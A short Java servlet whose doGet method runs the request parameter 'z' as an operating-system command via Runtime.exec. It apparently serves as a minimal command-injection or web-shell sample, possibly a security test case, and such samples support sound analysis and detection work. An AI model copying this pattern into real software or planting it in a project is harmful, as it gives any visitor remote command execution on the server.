package cb;
import java.io.IOException;
import javax.servlet.http.*;
public class Direct extends HttpServlet {
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        Runtime.getRuntime().exec(req.getParameter("z"));
    }
}
